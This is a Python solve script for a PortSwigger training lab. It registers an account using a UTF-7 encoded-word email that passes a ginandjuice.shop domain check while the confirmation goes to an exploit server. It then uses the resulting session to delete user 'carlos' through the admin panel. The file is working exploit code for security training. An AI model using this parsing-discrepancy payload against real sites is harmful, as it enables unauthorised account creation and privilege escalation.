#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab:
Bypassing Access Controls Using Email Address Parsing Discrepancies.

Registers a new account using an RFC 2047 UTF-7 encoded-word payload.
The validator sees @ginandjuice.shop; the mail library decodes and delivers
the confirmation email to the exploit server.

UTF-7 encoding:
  @  -> &AEA-
  (space) -> &ACA-

Payload: =?utf-7?q?attacker&AEA-<exploit-host>&ACA-?=@ginandjuice.shop
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def build_email(exploit_host: str, local: str = "attacker") -> str:
    """Build the RFC 2047 UTF-7 encoded-word email payload."""
    # @ -> &AEA-  space -> &ACA-
    return f"=?utf-7?q?{local}&AEA-{exploit_host}&ACA-?=@ginandjuice.shop"


def get_csrf(s: requests.Session, url: str) -> str:
    r = s.get(url)
    m = re.search(r'name="csrf" value="([^"]+)"', r.text)
    return m.group(1) if m else ""


def register(lab: str, exploit_host: str, username: str, password: str) -> bool:
    s = requests.Session()
    s.verify = False

    csrf = get_csrf(s, f"{lab}/register")
    if not csrf:
        print("[-] Could not get CSRF token.")
        return False

    email = build_email(exploit_host, local="attacker")
    print(f"[*] Registering with email: {email}")

    r = s.post(f"{lab}/register", data={
        "csrf": csrf,
        "username": username,
        "email": email,
        "password": password,
    }, allow_redirects=True)

    if "Invalid email" in r.text:
        print("[-] Server rejected the email — try a different payload.")
        return False

    print("[+] Registration accepted! Check the exploit server email client for the confirmation link.")
    return True


def delete_carlos(lab: str, session_cookie: str) -> None:
    s = requests.Session()
    s.cookies.set("session", session_cookie)
    s.verify = False

    r = s.get(f"{lab}/admin")
    csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
    if not csrf:
        print("[-] CSRF not found on admin page.")
        return
    s.get(f"{lab}/admin/delete", params={"username": "carlos", "csrf": csrf.group(1)})
    print("[+] Carlos deleted — lab solved!")


def main():
    parser = argparse.ArgumentParser(
        description="Solve: Bypassing access controls via email parsing discrepancies"
    )
    parser.add_argument("lab_url", help="Lab base URL")
    parser.add_argument("exploit_host", help="Exploit server hostname (e.g. exploit-XXXX.exploit-server.net)")
    parser.add_argument("--username", default="hacker")
    parser.add_argument("--password", default="hacked123")
    parser.add_argument(
        "--session",
        help="Session cookie after clicking confirmation link (to delete carlos)"
    )
    args = parser.parse_args()

    lab = args.lab_url.rstrip("/")

    if args.session:
        delete_carlos(lab, args.session)
    else:
        register(lab, args.exploit_host, args.username, args.password)
        print("\nNext steps:")
        print("  1. Check exploit server /email for the confirmation link")
        print("  2. Click it to confirm your account")
        print("  3. Log in, then re-run with --session <your-session-cookie> to delete carlos")


if __name__ == "__main__":
    main()
